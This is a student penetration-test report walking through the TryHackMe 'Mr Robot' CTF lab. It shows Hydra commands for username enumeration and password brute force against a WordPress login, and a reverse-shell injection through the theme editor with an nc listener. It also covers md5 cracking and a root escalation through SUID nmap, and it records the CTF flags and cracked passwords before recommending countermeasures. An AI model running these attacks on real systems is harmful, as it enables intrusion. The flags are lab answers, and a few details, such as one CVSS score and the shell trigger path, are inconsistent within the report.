# Penetration Testing Report — TryHackMe Mr Robot CTF

| | |
|---|---|
| **Course** | Penetration Testing |
| **Instructor** | George Stergiopoulos |
| **Institution** | Athens University of Economics and Business |
| **Date** | March 2025 |

---

## Confirmed Vulnerabilities — Summary

| # | Vulnerability | CWE | Severity | CVSS 4.0 | Exploitation | Countermeasure |
|:-:|---|---|:-:|:-:|:-:|:-:|
| 1 | Arbitrary File Upload via WordPress Theme Editor — Remote Code Execution | [CWE-434](https://cwe.mitre.org/data/definitions/434.html) | **Critical** | **9.4** | [§4.2](#42-remote-code-execution-via-wordpress-theme-editor) | [§5.3](#53-arbitrary-file-upload-via-wordpress-theme-editor) |
| 2 | User Enumeration & Missing Brute Force Protection | [CWE-307](https://cwe.mitre.org/data/definitions/307.html) | **Critical** | **9.2** | [§4.1](#41-wordpress-credential-brute-force-via-hydra) | [§5.2](#52-user-enumeration--missing-brute-force-protection) |
| 3 | Privilege Escalation via SUID Nmap Binary | [CWE-269](https://cwe.mitre.org/data/definitions/269.html) | **High** | **7.7** | [§4.4](#44-privilege-escalation-via-suid-nmap-binary) | [§5.5](#55-privilege-escalation-via-suid-nmap-binary) |
| 4 | Credential Exposure via Insecure Password Hashing (MD5) | [CWE-328](https://cwe.mitre.org/data/definitions/328.html) | **Medium** | **6.9** | [§4.3](#43-credential-exposure-via-insecure-password-hashing-md5) | [§5.4](#54-credential-exposure-via-insecure-password-hashing-md5) |

---

## 1. Environment Setup

### 1.1 Setup Overview

The Mr Robot CTF is a hosted room on TryHackMe, a platform that provides pre-configured vulnerable VMs accessible through a VPN tunnel. The target machine runs on TryHackMe's infrastructure and is reached by connecting the Kali Linux VM to TryHackMe's network via OpenVPN. Once connected, the Kali VM receives a virtual IP on the TryHackMe network and can reach the target machine directly.

```
Host Machine (Windows)
  └── VirtualBox
        └── Kali Linux VM
              └── OpenVPN Tunnel  →  TryHackMe Network
                                        └── Mr Robot VM (10.112.182.41)
```

### 1.2 Kali Linux VM Setup

Kali Linux was installed using the official pre-built VirtualBox image, available at [https://www.kali.org/get-kali/#kali-virtual-machines](https://www.kali.org/get-kali/#kali-virtual-machines)

![Kali pre-built VM download page](/images/Kali-VM-Download.png)

The downloaded `.vdi` file was added to VirtualBox via **Machine → Add**

![Adding the Kali .vdi in VirtualBox](/images/VirtualBox-Kali-vdi.png)

Once added, the VM appears in VirtualBox ready to start

![Kali VM imported and ready](/images/VirtualBox-Kali-Imported.png)

### 1.3 OpenVPN Setup

To connect to TryHackMe's network, the OpenVPN configuration file was downloaded from the [TryHackMe Access page](https://tryhackme.com/access).

![OpenVPN Download Configuration File 1](/images/OpenVPN-Download-Configuration-File-1.png)

![OpenVPN Download Configuration File 2](/images/OpenVPN-Download-Configuration-File-2.png)

The VPN connection was then established from the terminal using:
```bash
sudo openvpn ~/Downloads/eu-central-1-johnpapadatos77777-regular.ovpn
```

![OpenVPN Command Execution](/images/OpenVPN-Command-Execution.png)

The connection was confirmed by verifying the `Initialization Sequence Completed` message in the terminal output, and by checking the TryHackMe Access page which showed the connection status as **Connected** with the assigned internal virtual IP address:

![OpenVPN Command Results](/images/OpenVPN-Command-Results.png)

> **Note:** The OpenVPN terminal must remain open for the duration of the assessment. Closing it will drop the VPN tunnel and terminate the connection to the TryHackMe network.

### 1.4 Mr Robot Room Setup

With the VPN active, the Mr Robot room was started from the TryHackMe dashboard at [https://tryhackme.com/room/mrrobot](https://tryhackme.com/room/mrrobot). The objective of the room is to find the three keys hidden on the target machine.

![TryHackMe Start Machine](/images/TryHackMe-Start-Machine.png)

After a few seconds of provisioning, TryHackMe assigned the target machine its IP address (`10.112.182.41`).

![TryHackMe Copy Target IP](/images/TryHackMe-Copy-Target-IP.png)

---

## 2. Reconnaissance

### 2.1 Scope & Methodology

The reconnaissance phase aimed to map the target's attack surface, focused on the following objectives:
- Discover open ports, running services, and the operating system
- Discover hidden directories and endpoints

### 2.2 Port Scanning & Service Enumeration

An Nmap scan was performed to identify open ports, detect service versions, run default NSE scripts, and detect the operating system:
```bash
nmap -sV -sC -O 10.112.182.41
```

![nmap Scan Results](/images/nmap-Scan-Results.png)

The scan revealed the following open ports and services:

| Port | State | Service | Version |
|------|-------|---------|---------|
| 22/tcp | open | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 |
| 80/tcp | open | HTTP | Apache httpd |
| 443/tcp | open | HTTPS | Apache httpd |

Nmap's OS detection estimated the target as **Linux 4.15 – 5.19** with 91% confidence.

### 2.3 Directory & Endpoint Enumeration

**GoBuster** was used to discover hidden paths and files on the target. The scan was run using the `common.txt` wordlist with a reduced thread count and delay to avoid overwhelming the target:
```bash
gobuster dir -u http://10.112.182.41 -w /usr/share/seclists/Discovery/Web-Content/common.txt -o mr-robot-gobuster-common.txt -t 5 --delay 100ms
```

![gobuster Command](/images/gobuster-Command.png)

![gobuster Results](/images/gobuster-Results.png)

The scan revealed the following notable paths:

| Path | Status | Notes |
|------|--------|-------|
| `/.htpasswd` | 403 | Password file — access denied |
| `/admin` | 301 | Redirects to `/admin/` |
| `/dashboard` | 302 | Redirects to `/wp-admin/` |
| `/index.html` | 200 | Main page (1158 bytes) |
| `/intro` | 200 | Large media file (516314 bytes) |
| `/license` | 200 | License file (309 bytes) |
| `/login` | 302 | Redirects to `/wp-login.php` |
| `/phpmyadmin` | 403 | phpMyAdmin — access denied |
| `/readme` | 200 | WordPress readme |
| `/robots.txt` | 200 | robots.txt file |
| `/sitemap.xml` | 200 | XML sitemap |
| `/video` | 301 | Video directory |
| `/wp-admin` | 301 | WordPress admin panel |
| `/wp-config` | 200 | WordPress configuration — empty response |
| `/wp-content` | 301 | WordPress content directory |
| `/wp-cron` | 200 | WordPress cron — empty response |
| `/wp-includes` | 301 | WordPress core includes |
| `/wp-links-opml` | 200 | WordPress blogroll export |
| `/wp-load` | 200 | WordPress bootstrap — empty response |
| `/wp-login` | 200 | WordPress login page (2671 bytes) |
| `/wp-mail` | 500 | WordPress mail handler — server error |
| `/wp-settings` | 500 | WordPress settings — server error |
| `/wp-signup` | 302 | Redirects to `/wp-login.php?action=register` |

The results revealed that the target runs WordPress with MySQL and exposed several key paths such as the login page (`/wp-login`), the admin panel (`/wp-admin`), and a restricted `phpMyAdmin`.

### 2.4 robots.txt Analysis

The `robots.txt` file was retrieved by navigating to `http://10.112.182.41/robots.txt`. The file contained two entries:
```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

![TryHackMe Mr Robot robots](/images/TryHackMe-Mr-Robot-robots.png)

Both entries reference files hosted on the server. The `robots.txt` file is intended as an advisory for web crawlers to avoid indexing certain paths. It provides no access control and effectively advertises the existence of the listed resources to anyone who reads it.

#### 2.4.1 key-1-of-3.txt

The first key was retrieved by navigating directly to the file path:

![TryHackMe First Key](/images/TryHackMe-First-Key.png)

The key (`073403c8a58a1f80d943455fb30724b9`) was submitted to the TryHackMe room and confirmed as correct:

![TryHackMe First Key Submission](/images/TryHackMe-First-Key-Submission.png)

> **Key 1 of 3** — obtained directly from a file exposed via `robots.txt`, with no authentication or exploitation required.

#### 2.4.2 fsocity.dic

The `fsocity.dic` is a dictionary file. Navigating directly to the file path displayed its contents in the browser, revealing a large list of words. The file was saved locally using **Save Page As**:

![TryHackMe Dictionary Download](/images/TryHackMe-Dictionary-Download.png)

---

## 3. Vulnerability Scanning

### 3.1 Scope & Methodology

Vulnerability scanning was conducted using Burp Suite configured as an intercepting proxy. The WordPress login page was examined manually to understand the authentication flow.

### 3.2 Burp Suite — Manual Application Analysis

Burp Suite was configured as an intercepting proxy using its built-in browser, ensuring all traffic between the browser and the application was captured for analysis.

![Burp Open Browser](/images/Burp-Open-Browser.png)

#### 3.2.1 User Enumeration via Login Error Messages

The WordPress login page at `/wp-login.php` was tested with arbitrary credentials (`admin` / `admin`). The application responded with `ERROR: Invalid username`, explicitly confirming that the submitted username does not exist.

![TryHackMe WP Login Failure](/images/TryHackMe-WP-Login-Failure.png)

This error message reveals that WordPress differentiates between an invalid username and a wrong password for a valid username. When a valid username is submitted with an incorrect password, the application instead responds with `ERROR: The password you entered for the username X is incorrect`.

![TryHackMe WP Login Failure Password](/images/TryHackMe-WP-Login-Failure-Password.png)

| Submitted Username | Error Message | Implication |
|--------------------|---------------|-------------|
| Non-existent | `Invalid username` | Username does not exist |
| Valid (wrong password) | `The password you entered for the username X is incorrect` | Username exists, password is wrong |

This differentiation allows an attacker to enumerate valid usernames before attempting password attacks, reducing the brute-force search space from `users × passwords` to just `passwords`.

---

## 4. Exploitation

### 4.1 WordPress Credential Brute Force via Hydra

| | |
|---|---|
| **Vulnerability** | User Enumeration & Missing Brute Force Protection |
| **CWE** | [CWE-307](https://cwe.mitre.org/data/definitions/307.html): Improper Restriction of Excessive Authentication Attempts |
| **CVSS Score** | 9.2 (Critical) |
| **CVSS Vector** | CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N |

#### Discovery & Methodology

During vulnerability scanning, the WordPress login page was found to disclose whether a submitted username exists through differentiated error messages. The `fsocity.dic` dictionary recovered from `robots.txt` during reconnaissance was available as a wordlist for both username enumeration and password brute-forcing.

#### Phase 1 — Username Enumeration

Leveraging the user enumeration vulnerability identified during scanning, **Hydra** was used to brute-force valid usernames against the full `fsocity.dic` wordlist recovered from `robots.txt`. The `Invalid username` error message was used as the failure condition, meaning any response that does not contain this string indicates a valid username:
```bash
hydra -L ~/Downloads/fsocity.dic -p test 10.112.182.41 http-post-form "/wp-login.php:log=^USER^&pwd=^PWD^:Invalid username" -t 5
```

![Hydra User Enumeration Command](/images/Hydra-User-Enumeration-Command.png)

Hydra identified three hits before the scan was stopped: `Elliot`, `elliot`, and `ELLIOT`. All three are case variations of the same account, as WordPress treats usernames as case-insensitive.

![Hydra User Enumeration Results](/images/Hydra-User-Enumeration-Results.png)

#### Phase 2 — Password Brute Force

With the username confirmed, the `fsocity.dic` wordlist was deduplicated before running the password attack to reduce unnecessary attempts:
```bash
sort ~/Downloads/fsocity.dic | uniq > ~/Downloads/fsocity-sorted.dic
```

Hydra was then configured to brute-force the password using the deduplicated wordlist. The full login form parameters captured from Burp Suite were used, along with a success-based matching condition (`S=302`) that triggers on the HTTP 302 redirect issued after a successful login:
```bash
hydra -l Elliot -P ~/Downloads/fsocity-sorted.dic 10.112.182.41 http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&redirect_to=http%3A%2F%2F10.112.182.41%2Fwp-admin%2F&testcookie=1:S=302" -t 5
```

![Hydra Password Cracking Command](/images/Hydra-Password-Cracking-Command.png)

Hydra successfully recovered the password `ER28-0652` for the `Elliot` account.

#### Result

The recovered credentials were used to log in to the WordPress admin dashboard via Burp Suite's browser. The login was successful, granting full administrative access.

![TryHackMe Successful Login](/images/TryHackMe-Successful-Login.png)

### 4.2 Remote Code Execution via WordPress Theme Editor

| | |
|---|---|
| **Vulnerability** | Arbitrary File Upload via WordPress Theme Editor |
| **CWE** | [CWE-434](https://cwe.mitre.org/data/definitions/434.html): Unrestricted Upload of File with Dangerous Type |
| **CVSS Score** | 9.4 (Critical) |
| **CVSS Vector** | CVSS:4.0/AV:N/AC:L/AT:N/PR:H/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H |

#### Discovery & Methodology

With administrative access to the WordPress dashboard, the built-in Theme Editor (**Appearance → Editor**) was examined. WordPress allows administrators to edit PHP files of any installed theme directly from the browser. This is a well-known post-authentication attack vector since any PHP file within a theme can be replaced with a reverse shell, and then triggered by navigating to the corresponding URL.

#### Exploitation

**Step 1 — Identify the Kali VM's VPN IP**

The reverse shell needs to connect back to the Kali VM. The internal virtual IP assigned by the OpenVPN tunnel (`192.168.195.90`) was obtained from the TryHackMe Access page.

![VM IP OpenVPN](/images/VM-IP-OpenVPN.png)

**Step 2 — Start the listener**

A Netcat listener was started on the Kali VM on port `4444`:
```bash
nc -lvnp 4444
```

![Netcat Listener](/images/Netcat-Listener.png)

**Step 3 — Inject the payload**

The contents of `404.php` in the Twenty Fifteen theme were replaced entirely with the [Pentest Monkey PHP reverse shell](https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/refs/heads/master/php-reverse-shell.php). The `$ip` and `$port` variables were modified to point to the Kali VM's VPN IP and the listening port.

![TryHackMe Replace 404 with Reverse Shell](/images/TryHackMe-Replace-404-with-Reverse-Shell.png)

**Step 4 — Trigger the shell**

The injected file was triggered by navigating to a non-existent page, which causes WordPress to load the `404.php` template:
```
http://10.112.182.41/wp-includes/themes/TwentyFifteen/404.php
```

A reverse shell was received on the Netcat listener, providing command execution as the `daemon` user.

![TryHackMe Reverse Shell Access](/images/TryHackMe-Reverse-Shell-Access.png)

#### Result

Initial foothold on the target system was established as `daemon`.

### 4.3 Credential Exposure via Insecure Password Hashing (MD5)

| | |
|---|---|
| **Vulnerability** | Credential Exposure via Insecure Password Hashing |
| **CWE** | [CWE-328](https://cwe.mitre.org/data/definitions/328.html): Use of Weak Hash |
| **CVSS Score** | 6.9 (Medium) |
| **CVSS Vector** | CVSS:4.0/AV:L/AC:L/AT:N/PR:L/UI:N/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N |

#### Discovery & Methodology

With an initial shell as `daemon`, the `/home` directory was enumerated. A single user directory was found: `/home/robot`, containing two files:

| File | Permissions | Notes |
|------|------------|-------|
| `key-2-of-3.txt` | `-r--------` (owner: robot) | Second CTF key — readable only by `robot` |
| `password.raw-md5` | `-rw-r--r--` (world-readable) | MD5 hash of `robot`'s password |

Attempting to read the key file as `daemon` was denied:

![TryHackMe Second Key Permission Denied](/images/TryHackMe-Second-Key-Permission-Denied.png)

The password hash file however was world-readable and contained `robot`'s password MD5 hash:
```
robot:c3fcd3d76192e4007dfb496cca67e13b
```

#### Exploitation

The MD5 hash was submitted to [CrackStation](https://crackstation.net/), an online service that maintains precomputed rainbow tables for common hash algorithms. The password was recovered instantly:

![CrackStation Robot Password](/images/CrackStation-Robot-Password.png)

| Hash | Type | Result |
|------|------|--------|
| `c3fcd3d76192e4007dfb496cca67e13b` | md5 | `abcdefghijklmnopqrstuvwxyz` |

With the cracked password, a lateral move from `daemon` to `robot` was performed using `su`:
```bash
su - robot
```

#### Result

**Key 2 of 3** (`822c73956184f694993bede3eb39f959`) was now readable:

![TryHackMe Second Key](/images/TryHackMe-Second-Key.png)

The key was submitted to the TryHackMe room and confirmed as correct:

![TryHackMe Second Key Submission](/images/TryHackMe-Second-Key-Submission.png)

### 4.4 Privilege Escalation via SUID Nmap Binary

| | |
|---|---|
| **Vulnerability** | Privilege Escalation via SUID Nmap Binary |
| **CWE** | [CWE-269](https://cwe.mitre.org/data/definitions/269.html): Improper Privilege Management |
| **CVSS Score** | 7.3 (High) |
| **CVSS Vector** | CVSS:4.0/AV:L/AC:L/AT:P/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N |

#### Discovery & Methodology

With shell access as `robot`, the next objective was to escalate to `root`. A standard privilege escalation enumeration was performed by searching for binaries with the SUID bit set:
```bash
find / -perm -u=s -type f 2>/dev/null
```

Among the results, there was `/usr/local/bin/nmap`. The **Nmap 3.81** includes an interactive mode (`--interactive`). In interactive mode, Nmap drops to a shell prompt that allows arbitrary command execution. Because the binary has the SUID bit set and is owned by root, any commands executed from within interactive mode run with root privileges. This is a well-documented privilege escalation vector catalogued on [GTFOBins](https://gtfobins.github.io/gtfobins/nmap/).

#### Exploitation

Nmap's interactive mode was launched:
```bash
nmap --interactive
```

From the interactive prompt, the `/root` directory was listed, revealing `key-3-of-3.txt`. The file was read using its full path:
```
nmap> ls /root
nmap> cat /root/key-3-of-3.txt
```

![TryHackMe Third Key](/images/TryHackMe-Third-Key.png)

#### Result

**Key 3 of 3** (`04787ddef27c3dee1ee161b21670b4e4`) was retrieved with root privileges. The key was submitted to the TryHackMe room, completing the room.

![TryHackMe Third Key Submission](/images/TryHackMe-Third-Key-Submission.png)

---

## 5. Countermeasures & Recommendations

### 5.1 Sensitive Data Exposure via robots.txt

**Do not list sensitive files in robots.txt** — the `robots.txt` file is publicly readable and offers no access control. Listing sensitive paths in it has the opposite of the intended effect: it draws attention to resources that should be protected.

**Restrict access at the server level** — if a file must exist on the server but should not be publicly accessible, web server access controls (e.g., Apache `<Directory>` directives or `.htaccess` rules) should be used to deny access. Relying on `robots.txt` as a security mechanism provides no protection against any client that simply ignores the directive.

### 5.2 User Enumeration & Missing Brute Force Protection

**Uniform error messages** — the login page should return a generic message such as "Invalid username or password" regardless of whether the submitted username exists. The current behavior of returning "Invalid username" for non-existent accounts and "The password you entered for the username X is incorrect" for valid accounts allows an attacker to enumerate valid usernames, reducing the brute-force search space from `users × passwords` to just `passwords`.

**Implement account lockout or rate limiting** — the WordPress login form accepted unlimited authentication attempts with no lockout, delay, or CAPTCHA challenge. A lockout threshold should be enforced (e.g., lock the account for 15 minutes after 5 failed attempts) or a progressive CAPTCHA should be introduced after repeated failures.

**Enforce strong password policies** — the recovered password (`ER28-0652`) was present in a dictionary served by the target itself. A minimum length of 12+ characters with complexity requirements, combined with a check against known breached password lists (e.g., the Have I Been Pwned k-anonymity API), would render dictionary attacks ineffective.

### 5.3 Arbitrary File Upload via WordPress Theme Editor

**Disable the theme and plugin file editors** — WordPress provides a constant that disables the built-in file editor entirely. Adding the following line to `wp-config.php` prevents any authenticated user, including administrators, from editing PHP files through the dashboard:
```php
define('DISALLOW_FILE_EDIT', true);
```

This is a standard WordPress hardening measure recommended by the official WordPress security documentation. The theme and plugin editors provide no functionality that cannot be achieved through SFTP or version-controlled deployments, and their presence creates a direct path from compromised admin credentials to remote code execution.

**Update WordPress** — the installed version (4.3.1) is severely outdated and has accumulated numerous known vulnerabilities since its release. Keeping WordPress, its themes, and its plugins up to date is one of the most effective hardening measures available.

### 5.4 Credential Exposure via Insecure Password Hashing (MD5)

**Use a dedicated password hashing algorithm** — MD5 is a general-purpose hash function designed for speed, which makes it fundamentally unsuitable for password storage. The hash was cracked instantly against a precomputed rainbow table. Passwords should be hashed using a slow, memory-hard algorithm such as **bcrypt**, **argon2id**, or **scrypt**, which are specifically designed to resist brute-force and GPU-accelerated attacks.

**Apply salting** — the MD5 hash was unsalted, meaning it could be reversed via a simple rainbow table lookup without any computation. Each password hash should be computed with a unique random salt generated per user, ensuring that identical passwords produce different hashes and forcing an attacker to crack each hash independently.

**Restrict file permissions** — the `password.raw-md5` file was world-readable (`-rw-r--r--`), allowing any user on the system to read it. Files containing credentials or hashes must be restricted to the owning user (`chmod 600`) at minimum, and should ideally not exist on disk in plaintext form at all.

### 5.5 Privilege Escalation via SUID Nmap Binary

**Remove unnecessary SUID bits** — the SUID bit on `/usr/local/bin/nmap` allowed any local user to execute Nmap with root privileges. SUID should be removed from all binaries that do not strictly require it. A periodic audit using `find / -perm -u=s -type f` should be performed and compared against a known-good baseline. Tools like Nmap should never have SUID set in a production environment.

**Update or remove legacy software** — the installed Nmap version (3.81) includes an interactive mode that provides arbitrary command execution. Modern versions of Nmap (5.0+) have removed the `--interactive` flag entirely. Legacy software with known dangerous features should be updated or removed from the system.

---

## Author

- Ioannis Papadatos